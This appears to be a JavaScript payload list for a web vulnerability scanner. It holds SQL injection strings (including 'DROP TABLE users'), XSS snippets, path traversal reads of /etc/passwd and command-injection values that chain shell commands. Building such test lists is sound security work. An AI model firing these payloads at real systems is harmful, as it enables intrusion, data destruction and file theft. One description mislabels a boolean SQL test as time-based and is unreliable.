export const VULNERABILITY_PAYLOADS = {
  sql_injection: [
    {
      payload: "' OR '1'='1",
      description: "Boolean-based blind SQL injection using OR condition"
    },
    {
      payload: "' UNION SELECT 1,2,3--",
      description: "UNION-based SQL injection for data extraction"
    },
    {
      payload: "'; DROP TABLE users;--",
      description: "SQL injection with DROP TABLE command"
    },
    {
      payload: "' AND 1=1--",
      description: "Time-based blind SQL injection"
    },
    {
      payload: "admin' AND SLEEP(5)--",
      description: "Time-based blind SQL injection with delay"
    }
  ],
  
  xss: [
    {
      payload: "<script>alert('XSS')</script>",
      description: "Basic JavaScript injection for XSS"
    },
    {
      payload: "<img src=x onerror=alert('XSS')>",
      description: "Image-based XSS payload"
    },
    {
      payload: "javascript:alert('XSS')",
      description: "JavaScript protocol XSS"
    },
    {
      payload: "<svg onload=alert('XSS')>",
      description: "SVG-based XSS payload"
    },
    {
      payload: "\"><script>alert('XSS')</script>",
      description: "Attribute escape XSS payload"
    }
  ],
  
  lfi: [
    {
      payload: "../../../etc/passwd",
      description: "Linux password file access via path traversal"
    },
    {
      payload: "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
      description: "Windows hosts file access via path traversal"
    },
    {
      payload: "/etc/passwd",
      description: "Direct access to Linux password file"
    },
    {
      payload: "php://filter/read=convert.base64-encode/resource=index.php",
      description: "PHP filter to read source code"
    }
  ],
  
  command_injection: [
    {
      payload: "; ls -la",
      description: "Command chaining to list directory contents"
    },
    {
      payload: "| whoami",
      description: "Pipe command to show current user"
    },
    {
      payload: "&& cat /etc/passwd",
      description: "Command chaining to read password file"
    },
    {
      payload: "; ping -c 1 127.0.0.1",
      description: "Network command injection test"
    }
  ]
};

export const VULNERABILITY_CHECKS = {
  sql_injection: {
    description: "Tests for SQL injection vulnerabilities",
    severity: "critical"
  },
  xss: {
    description: "Tests for Cross-Site Scripting vulnerabilities",
    severity: "high"
  },
  csrf: {
    description: "Tests for Cross-Site Request Forgery protection",
    severity: "high"
  },
  idor: {
    description: "Tests for Insecure Direct Object Reference",
    severity: "high"
  },
  lfi: {
    description: "Tests for Local File Inclusion vulnerabilities",
    severity: "high"
  },
  command_injection: {
    description: "Tests for Command Injection vulnerabilities",
    severity: "critical"
  }
};
